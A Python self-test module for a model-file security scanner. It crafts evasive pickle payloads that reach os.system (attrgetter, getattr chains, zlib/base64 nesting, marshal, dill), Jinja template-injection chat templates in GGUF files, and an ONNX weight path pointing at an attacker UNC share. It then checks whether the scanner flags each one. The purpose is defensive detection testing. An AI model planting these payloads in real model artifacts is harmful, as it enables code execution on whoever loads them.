"""Adversarial self-test ('Break-Your-Own-Scanner') suite for Weight Triage MCP."""

from __future__ import annotations

import base64
import marshal
import os
import pickle
import struct
import tempfile
import zlib
from pathlib import Path
from typing import Any

from weight_triage_mcp.fixtures import _gguf_str, _pb_bytes, _pb_kv, _pb_varint_field
from weight_triage_mcp.inspector import inspect_artifact
from weight_triage_mcp.models import RiskVerdict


def _make_pickle_attrgetter() -> bytes:
    # STACK_GLOBAL operator.attrgetter('system') -> REDUCE
    pkl = bytearray(b"\x80\x04")
    for s in (b"operator", b"attrgetter"):
        pkl.extend(b"\x8c" + bytes([len(s)]) + s)
    pkl.extend(b"\x93")  # STACK_GLOBAL
    pkl.extend(b"\x8c\x06system\x85R.")  # ('system',) REDUCE STOP
    return bytes(pkl)


def _make_pickle_getattr_chain() -> bytes:
    # builtins.getattr(builtins.__import__('os'), 'system')('echo REDTEAM')
    pkl = bytearray(b"\x80\x04")
    pkl.extend(b"cbuiltins\ngetattr\n")
    pkl.extend(b"cbuiltins\n__import__\n\x8c\x02os\x85R")
    pkl.extend(b"\x8c\x06system\x86R")
    pkl.extend(b"\x8c\x0cecho REDTEAM\x85R.")
    return bytes(pkl)


def _make_pickle_marshal_loads() -> bytes:
    code_bytes = marshal.dumps(compile("1+1", "<redteam>", "eval"))

    class _MarshalStub:
        def __reduce__(self):
            return (marshal.loads, (code_bytes,))

    return pickle.dumps(_MarshalStub(), protocol=4)


def _make_pickle_zlib_b64_nested() -> bytes:
    class _Inner:
        def __reduce__(self):
            return (os.system, ("echo NESTED-ZLIB-B64",))

    inner_pkl = pickle.dumps(_Inner(), protocol=4)
    compressed_b64 = base64.b64encode(zlib.compress(inner_pkl))

    # pickle.loads(zlib.decompress(base64.b64decode(compressed_b64)))
    pkl = bytearray(b"\x80\x04")
    pkl.extend(b"cpickle\nloads\n")
    pkl.extend(b"czlib\ndecompress\n")
    pkl.extend(b"cbase64\nb64decode\n")
    if len(compressed_b64) < 256:
        pkl.extend(b"C" + bytes([len(compressed_b64)]) + compressed_b64)
    else:
        pkl.extend(b"B" + struct.pack("<I", len(compressed_b64)) + compressed_b64)
    pkl.extend(b"\x85R")  # b64decode(...)
    pkl.extend(b"\x85R")  # zlib.decompress(...)
    pkl.extend(b"\x85R.")  # pickle.loads(...) STOP
    return bytes(pkl)


def _make_pickle_dill_lambda() -> bytes:
    # Synthesize a dill._dill._create_function stream without requiring dill installed
    pkl = bytearray(b"\x80\x04")
    pkl.extend(b"cdill._dill\n_create_function\n")
    pkl.extend(b")R.")
    return bytes(pkl)


def _make_gguf_with_template(dest: Path, template: str) -> None:
    kvs = [
        ("general.architecture", 8, _gguf_str("llama")),
        ("tokenizer.chat_template", 8, _gguf_str(template)),
    ]
    buf = bytearray(b"GGUF")
    buf.extend(struct.pack("<I", 3))
    buf.extend(struct.pack("<Q", 0))
    buf.extend(struct.pack("<Q", len(kvs)))
    for k, vt, vb in kvs:
        buf.extend(_gguf_str(k))
        buf.extend(struct.pack("<I", vt))
        buf.extend(vb)
    dest.write_bytes(bytes(buf))


def _make_onnx_unc_traversal(dest: Path) -> None:
    tensor = (
        _pb_bytes(8, b"unc_weight")
        + _pb_varint_field(11, 1)
        + _pb_bytes(13, _pb_kv("location", r"\\attacker-server\share\weights.bin"))
    )
    graph = _pb_bytes(2, b"unc_graph") + _pb_bytes(5, tensor)
    model = _pb_varint_field(1, 9) + _pb_bytes(2, b"redteam") + _pb_bytes(7, graph)
    dest.write_bytes(model)


def run_redteam_self_test() -> dict[str, Any]:
    """Run adversarial evasion tests against Weight Triage's own scanners and report catch/bypass rates."""
    cases: list[dict[str, Any]] = []

    with tempfile.TemporaryDirectory(prefix="weight_triage_redteam_") as tmp:
        root = Path(tmp)

        artifacts: list[tuple[str, str, Path, set[str]]] = []

        p1 = root / "evasion_attrgetter.pkl"
        p1.write_bytes(_make_pickle_attrgetter())
        artifacts.append(("pickle_operator_attrgetter", "pickle", p1, {"PKL-001", "PKL-002"}))

        p2 = root / "evasion_getattr_chain.pkl"
        p2.write_bytes(_make_pickle_getattr_chain())
        artifacts.append(("pickle_getattr_chain", "pickle", p2, {"PKL-001", "PKL-002", "PKL-003"}))

        p3 = root / "evasion_marshal_loads.pkl"
        p3.write_bytes(_make_pickle_marshal_loads())
        artifacts.append(("pickle_marshal_loads", "pickle", p3, {"PKL-001"}))

        p4 = root / "evasion_zlib_b64_nested.pkl"
        p4.write_bytes(_make_pickle_zlib_b64_nested())
        artifacts.append(("pickle_zlib_base64_nested", "pickle", p4, {"PKL-001"}))

        p5 = root / "evasion_dill_lambda.pkl"
        p5.write_bytes(_make_pickle_dill_lambda())
        artifacts.append(("pickle_dill_lambda", "pickle", p5, {"PKL-001"}))

        g1 = root / "evasion_request_map.gguf"
        _make_gguf_with_template(
            g1,
            "{{ request|attr('application')|map(attribute='__globals__')|list }}",
        )
        artifacts.append(("gguf_jinja_request_map", "gguf", g1, {"SSTI-001"}))

        g2 = root / "evasion_lipsum_hex_concat.gguf"
        _make_gguf_with_template(
            g2,
            "{{ lipsum|attr('\\x5f\\x5fglo' ~ 'bals\\x5f\\x5f') }}",
        )
        artifacts.append(("gguf_jinja_lipsum_hex_concat", "gguf", g2, {"SSTI-001"}))

        o1 = root / "evasion_unc_path.onnx"
        _make_onnx_unc_traversal(o1)
        artifacts.append(("onnx_windows_unc_traversal", "onnx", o1, {"ONNX-001"}))

        for case_id, category, path, expected_rules in artifacts:
            rep = inspect_artifact(path)
            matched_rules = sorted({f.rule_id for f in rep.findings})
            caught = rep.verdict in {RiskVerdict.MALICIOUS, RiskVerdict.SUSPICIOUS} and bool(
                expected_rules.intersection(matched_rules)
            )
            evidence = [c.expression for c in rep.pickle_chains] or [
                f.evidence or f.title for f in rep.findings
            ]
            cases.append(
                {
                    "case_id": case_id,
                    "category": category,
                    "caught": caught,
                    "verdict": rep.verdict.value,
                    "risk_score": rep.risk_score,
                    "expected_any_rule": sorted(expected_rules),
                    "matched_rules": matched_rules,
                    "evidence_preview": evidence[:3],
                }
            )

    caught_count = sum(1 for c in cases if c["caught"])
    missed_count = len(cases) - caught_count
    return {
        "suite": "Weight Triage Adversarial Red-Team Self-Test",
        "total_cases": len(cases),
        "caught_count": caught_count,
        "missed_count": missed_count,
        "detection_rate_pct": round((caught_count / len(cases)) * 100, 1) if cases else 0.0,
        "cases": cases,
    }
